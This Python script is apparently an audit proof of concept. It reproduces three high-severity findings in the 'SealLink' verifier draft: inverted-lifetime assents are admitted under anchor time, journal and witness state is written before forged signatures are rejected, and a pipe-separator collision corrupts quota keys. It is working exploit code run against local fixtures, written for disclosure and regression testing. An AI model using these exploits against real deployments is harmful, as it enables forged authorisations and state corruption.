#!/usr/bin/env python3
"""
PoC 07 (HIGH H-07, H-08, H-09):
  - H-07 (D18-DEC-7B Regression): `verify_assent` admits inverted (`expires_at <= issued_at`)
    negative-lifetime assents when `anchor_time` enables `block_time_lag_slack_seconds = 7200`.
  - H-08 (Residual H-12): Pre-Auth `FencedJournal` & External CAS Witness mutations
    (`manifest-head` / `closure`) across `admit_and_reserve`, `verify_federation_disclosure`,
    `verify_migration(mode="stage" & mode="activate")`, and `verify_member_entry_proof`.
  - H-09 (Residual M-08): `_normalize_qkey` `|` separator collision & lossy deserialization
    in `FencedJournal.from_dict` when `unit` contains `|`.

Target: SealLink v1.0.0-draft.18 @ 4522c4baa63ca309034258e32f49db1fb4e2ef15
Exit 0 iff all exploits + negative controls reproduce cleanly.
"""
from __future__ import annotations

import copy
import sys
from pathlib import Path

ROOT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(ROOT / "tools"))
sys.path.insert(0, str(ROOT))

import build_refusal_matrix as rm
import seallink_ref as sl
import seallink_verifier as sv

GENESIS_MAIN = "000000000062b72c5e2ceb45fbc8587e807c155b0da735e6483dfba2f0a9c770"


def _h32(label: str) -> str:
    return sl.sha256(label.encode("utf-8")).hex()


def _kp(seed: str) -> dict[str, object]:
    return rm._kp(seed)


def attack_h07_inverted_assent_lifetime() -> None:
    fx = rm._base_invocation_fixture()
    ch = copy.deepcopy(fx["chain"])
    alice_pol = fx["_alice_owner_pol"]
    alice_reg = fx["_alice_reg"]
    alice_gr_sk = fx["_keys"]["alice_gr"]["sk"]
    alice_gr_x = fx["_keys"]["alice_gr"]["xonly"]
    rm.normalize_chain_fixture(ch)
    chv = sv.ChainView(ch)

    p2_kp = _kp("h07-p2")
    c_obj = {
        "clause_commitments": [_h32("c-clause-0")],
        "contract_salt": _h32("c-salt"),
        "genesis": GENESIS_MAIN,
        "network": "main",
        "parties": [
            {
                "name_pin": {"name": "id/alice", "owner_policy": alice_pol, "registration": alice_reg},
                "party_id": "p1",
                "role": "client",
                "signing_policy": {"m": 1, "pks": [alice_gr_x]},
            },
            {
                "party_id": "p2",
                "role": "provider",
                "signing_policy": {"m": 1, "pks": [p2_kp["xonly"]]},
            },
        ],
        "profile": "seallink-contract-general/1",
        "type": "seallink-contract/1",
        "window": {"not_before_height": 749000, "not_after_height": 755000},
    }
    cid = sl.object_id(c_obj)
    anchor_t = 1795219000
    v = sv.Tier1Verifier(enabled_modules=sv.Tier1Verifier._VALID_MODULES)

    assent_inv_p = {
        "expires_at": anchor_t + 1000,
        "genesis": GENESIS_MAIN,
        "issued_at": anchor_t + 5000,  # issued_at > expires_at (duration = -4000s!)
        "network": "main",
        "nonce": _h32("h07-nonce"),
        "party_id": "p1",
        "party_name": "id/alice",
        "party_role": "client",
        "target_id": cid,
        "target_type": "seallink-contract/1",
        "type": "seallink-assent/1",
    }
    assent_inv = sl.sign_envelope(assent_inv_p, [alice_gr_sk])

    r_ctrl_live = v.verify_assent(assent_inv, c_obj, None, chv, anchor_time=None)
    r_exp_anch = v.verify_assent(assent_inv, c_obj, None, chv, anchor_time=anchor_t, anchor_height=749900)

    print("[H-07 - D18-DEC-7B verify_assent Admits Inverted (expires_at < issued_at) Assents]")
    print(f"  Control (live, slack_s=0):                      verdict={r_ctrl_live.verdict}/{r_ctrl_live.refusal_code}")
    print(f"  EXPLOIT (anchored, issued_at=+5000, exp=+1000): verdict={r_exp_anch.verdict} (duration=-4000s!)")

    assert r_ctrl_live.verdict == "REFUSE" and r_ctrl_live.refusal_code == "CONTRACT_ASSENT_INVALID"
    assert r_exp_anch.verdict == "ADMIT"


def attack_h08_preauth_journal_and_cas_witness_mutations() -> None:
    v = sv.Tier1Verifier(enabled_modules=sv.Tier1Verifier._VALID_MODULES)

    # --- 8A: admit_and_reserve forged grant with recipient.mode="name" -> writes manifest-head BEFORE grant sig check! ---
    fx = rm._base_invocation_fixture()
    ch = copy.deepcopy(fx["chain"])
    atk_own = _kp("h08-atk-own")
    atk_auth = _kp("h08-atk-auth")
    atk_pol = {"kind": "key", "pk": atk_own["comp"]}
    atk_reg = {"txid": _h32("h08-atk-reg"), "vout": 0}
    atk_seal_tx = _h32("h08-atk-aseal-tx")
    ch["txs"][atk_seal_tx] = {
        "confirmed_height": 749000,
        "inputs": [rm.make_policy_input(_h32("h08-atk-aseal-in"), 0, atk_pol)],
        "outputs": {"0": {"script_pubkey_hex": rm._spk_hex(atk_pol)}},
    }
    atk_seal = {"script_policy": atk_pol, "txid": atk_seal_tx, "vout": 0}
    auth_head, auth_proofs = rm.make_salted_auth_set(
        "id/attacker",
        [{"key": atk_auth["xonly"], "label": "atk-auth", "seal": atk_seal}],
        salt_prefix="h08-atk-set",
    )
    atk_man = rm.bind_sets_manifest(ch, "id/attacker", atk_pol, atk_reg, auth_head=auth_head, seq=1)
    rm.normalize_chain_fixture(ch)
    chv = sv.ChainView(ch)

    forged_gp = copy.deepcopy(fx["bundle"]["grants"][0]["payload"])
    forged_gp["recipient"] = {
        "mode": "name",
        "name": "id/attacker",
        "owner_policy": atk_pol,
        "registration": atk_reg,
    }
    forged_g_env = sl.sign_envelope(forged_gp, [atk_auth["sk"]])  # INVALID issuer sig!
    forged_gid = sl.object_id(forged_gp)

    inv_p = copy.deepcopy(fx["invocation"]["payload"])
    inv_p["proof_path"][0]["grant_id"] = forged_gid
    inv_env = sl.sign_envelope(inv_p, [atk_auth["sk"]])
    bundle_8a = copy.deepcopy(fx["bundle"])
    bundle_8a["grants"] = [forged_g_env]
    bundle_8a["recipient_manifest"] = atk_man
    bundle_8a["recipient_auth_proof"] = auth_proofs[0]

    ew_8a: dict = {}
    j_8a = sv.FencedJournal(journal_id=_h32("h08-j8a"), external_witness=ew_8a, chain_scope=("main", GENESIS_MAIN))
    r_8a = v.admit_and_reserve(inv_env, bundle_8a, chv, j_8a, fx["executor_cfg"], actual_message_meta={"folder": "Invoices"})

    # --- 8B: verify_federation_disclosure forged grant referencing ANY spent UTXO -> writes SEAL_SPENT closure! ---
    ch_8b = copy.deepcopy(fx["chain"])
    spent_tx = _h32("h08-any-spent-utxo")
    spender_tx = _h32("h08-spender")
    ch_8b["txs"][spent_tx] = {
        "confirmed_height": 749000,
        "inputs": [rm.make_policy_input(_h32("h08-sp-in"), 0, atk_pol)],
        "outputs": {"0": {"script_pubkey_hex": rm._spk_hex(atk_pol), "spent_by_txid": spender_tx}},
    }
    ch_8b["txs"][spender_tx] = {
        "confirmed_height": 749010,
        "inputs": [rm.make_policy_input(spent_tx, 0, atk_pol)],
        "outputs": {},
    }
    rm.normalize_chain_fixture(ch_8b)
    forged_fgp = copy.deepcopy(fx["bundle"]["grants"][0]["payload"])
    forged_fgp["revocation"]["seal"] = {"script_policy": atk_pol, "txid": spent_tx, "vout": 0}
    forged_fg_env = sl.sign_envelope(forged_fgp, [atk_auth["sk"]])  # INVALID issuer sig!
    ew_8b: dict = {}
    j_8b = sv.FencedJournal(journal_id=_h32("h08-j8b"), external_witness=ew_8b, chain_scope=("main", GENESIS_MAIN))
    fed_pol = {"require_contour_a": False, "trusted_peers": ["id/peer-b"]}
    peer_ctx = {
        "issuance_txid": fx["invocation"]["payload"]["proof_path"][0]["issuance_txid"],
        "phase": "screening",
        "route_hops": [{"actor": "id/peer-b", "role": "counterparty"}],
    }
    r_8b = v.verify_federation_disclosure(fed_pol, peer_ctx, forged_fg_env, sv.ChainView(ch_8b), journal=j_8b)

    # --- 8C: verify_migration(mode="stage") writes SUBJECT_ENDED closure BEFORE checking migration signature! ---
    fx_o = rm._build_base_origin_fixture()
    ch_8c = copy.deepcopy(fx_o["chain"])
    ss = fx_o["origin_bundle"]["origin"]["payload"]["status_seal"]
    end_sk = fx_o["_keys"]["reg_cred"]["sk"]
    end_auth = fx_o["origin_bundle"]["origin"]["payload"]["issuer"]
    end_rec = sl.sign_envelope({
        "basis_sha256": _h32("h08-end-basis"), "genesis": GENESIS_MAIN, "issued_at": 1795220000,
        "issuer": end_auth, "network": "main", "origin_id": fx_o["_origin_id"],
        "reason": "dematerialization", "status_prev_outpoint": {"txid": ss["txid"], "vout": ss["vout"]},
        "type": "seallink-end/1",
    }, [end_sk])
    end_tx = _h32("h08-end-spend")
    f_end = sl.encode_opreturn(0x09, sl.content_addr(end_rec)).hex()
    ch_8c["txs"][ss["txid"]]["outputs"][str(ss["vout"])]["spent_by_txid"] = end_tx
    ch_8c["txs"][end_tx] = {
        "confirmed_height": 749100,
        "inputs": [rm.make_policy_input(ss["txid"], ss["vout"], ss["script_policy"])],
        "opreturn_hex": f_end, "outputs": {"0": {"script_pubkey_hex": f_end}},
    }
    rm.normalize_chain_fixture(ch_8c)
    ob_ended = copy.deepcopy(fx_o["origin_bundle"])
    ob_ended["end_record"] = end_rec
    b1 = ob_ended["name_binding"]
    src_pin = {"name": b1["name"], "owner_policy": b1["owner_policy"], "registration": b1["registration"]}
    mig_id = _h32("h08-mig-id")
    inv_obj = {"holder_name": b1["name"], "items": [], "label": "primary", "migration_id": mig_id, "service_type": "mail"}
    mig_env = sl.sign_envelope({
        "dest_executor": src_pin, "genesis": GENESIS_MAIN, "holder": src_pin,
        "inventory_sha256": sl.sha256(sl.jcs_encode(inv_obj)).hex(),
        "issued_at": 1795220000, "journal_commitment": _h32("jc"), "journal_pos": 0,
        "label": "primary", "migration_id": mig_id, "network": "main",
        "outstanding_exposure": [], "service_type": "mail",
        "source_executor": src_pin, "type": "seallink-migration/1",
    }, [atk_auth["sk"]])  # COMPLETELY FORGED signature!
    ew_8c: dict = {}
    j_8c = sv.FencedJournal(journal_id=_h32("h08-j8c"), external_witness=ew_8c, chain_scope=("main", GENESIS_MAIN))
    v_o = sv.Tier1Verifier(trusted_origin_issuer_pins=fx_o["trusted_origin_issuer_pins"], enabled_modules=sv.Tier1Verifier._VALID_MODULES)
    r_8c = v_o.verify_migration(
        mig_env,
        {"inventory": inv_obj, "source_journal_commitment": _h32("jc"), "source_journal_pos": 0},
        j_8c, sv.ChainView(ch_8c),
        origin_bundle=ob_ended, mode="stage", local_executor_pin=src_pin,
    )

    # --- 8D: verify_member_entry_proof writes manifest-head BEFORE checking member_pin equality! ---
    mem_head, mem_proofs = rm.make_salted_member_set(
        "id/attacker",
        [{"name": "id/real-member", "owner_policy": atk_pol, "registration": atk_reg, "roles": ["staff"], "seal": atk_seal}],
        seq=2,
        salt_prefix="h08-mem-set",
    )
    ch_8d = copy.deepcopy(fx["chain"])
    ch_8d["txs"][atk_seal_tx] = copy.deepcopy(ch["txs"][atk_seal_tx])
    atk_man_m = rm.bind_sets_manifest(
        ch_8d, "id/attacker", atk_pol, atk_reg,
        extra_sets={"members": {"seq": 2, "sha256": sl.content_addr(mem_head)}},
        seq=2,
    )
    rm.normalize_chain_fixture(ch_8d)
    wrong_pin = {"name": "id/wrong-member", "owner_policy": atk_pol, "registration": atk_reg}
    ew_8d: dict = {}
    j_8d = sv.FencedJournal(journal_id=_h32("h08-j8d"), external_witness=ew_8d, chain_scope=("main", GENESIS_MAIN))
    r_8d = v.verify_member_entry_proof(
        mem_proofs[0], wrong_pin, "id/attacker", atk_man_m, sv.ChainView(ch_8d),
        journal=j_8d, expected_registration=atk_reg, expected_owner_policy=atk_pol,
    )

    print("[H-08 - Residual H-12 Pre-Auth FencedJournal & External CAS Witness Mutations]")
    print(f"  8A admit_and_reserve (forged grant):          {r_8a.verdict}/{r_8a.refusal_code}, j.pos={j_8a.pos}, ew.pos={ew_8a['pos']}, kinds={[e['kind'] for e in j_8a.entries]}")
    print(f"  8B verify_federation_disclosure (forged):     {r_8b.verdict}/{r_8b.refusal_code}, j.pos={j_8b.pos}, ew.pos={ew_8b['pos']}, kinds={[e['kind'] for e in j_8b.entries]}")
    print(f"  8C verify_migration(mode='stage', forged):    {r_8c.verdict}/{r_8c.refusal_code}, j.pos={j_8c.pos}, ew.pos={ew_8c['pos']}, kinds={[e['kind'] for e in j_8c.entries]}")
    print(f"  8D verify_member_entry_proof (wrong member):  {r_8d.verdict}/{r_8d.refusal_code}, j.pos={j_8d.pos}, ew.pos={ew_8d['pos']}, kinds={[e['kind'] for e in j_8d.entries]}")

    assert r_8a.verdict == "REFUSE" and j_8a.pos == 1 and ew_8a["pos"] == 1
    assert r_8b.verdict == "REFUSE" and r_8b.refusal_code == "SEAL_SPENT" and j_8b.pos == 1 and ew_8b["pos"] == 1
    assert r_8c.verdict == "REFUSE" and r_8c.refusal_code == "SUBJECT_ENDED" and j_8c.pos == 1 and ew_8c["pos"] == 1
    assert r_8d.verdict == "REFUSE" and j_8d.pos == 1 and ew_8d["pos"] == 1


def attack_h09_normalize_qkey_pipe_collision() -> None:
    t_a = ("seallink/count", "mailbox:id/alice:work", "a|b", "term")
    t_b = ("seallink/count", "mailbox:id/alice:work|a", "b", "term")
    assert t_a != t_b
    assert sv._normalize_qkey(t_a) == t_a and sv._normalize_qkey(t_b) == t_b

    s_a = "|".join(t_a)
    s_b = "|".join(t_b)
    assert s_a == s_b
    norm_a = sv._normalize_qkey(s_a)
    norm_b = sv._normalize_qkey(s_b)

    j = sv.FencedJournal.from_dict({
        "journal_id": _h32("h09-j"),
        "chain_scope": ["main", GENESIS_MAIN],
        "quotas_used": [{"scope": "own:g1", "quota_key": s_a, "bucket_id": "term", "used": 99}],
    })

    print("[H-09 - Residual M-08 _normalize_qkey '|' Separator Collision in FencedJournal.from_dict]")
    print(f"  Tuple A: {t_a} -> str={s_a!r} -> _normalize_qkey={norm_a}")
    print(f"  Tuple B: {t_b} -> str={s_b!r} -> _normalize_qkey={norm_b}")
    print(f"  from_dict balance on Tuple A={j.quotas_used.get(('own:g1', t_a, 'term'), 0)} (DROPPED!), Tuple B={j.quotas_used.get(('own:g1', t_b, 'term'), 0)} (POISONED!)")

    assert norm_a == norm_b == t_b
    assert j.quotas_used.get(("own:g1", t_a, "term"), 0) == 0
    assert j.quotas_used.get(("own:g1", t_b, "term"), 0) == 99


if __name__ == "__main__":
    attack_h07_inverted_assent_lifetime()
    attack_h08_preauth_journal_and_cas_witness_mutations()
    attack_h09_normalize_qkey_pipe_collision()
    print("POC_07_REPRODUCED_OK")
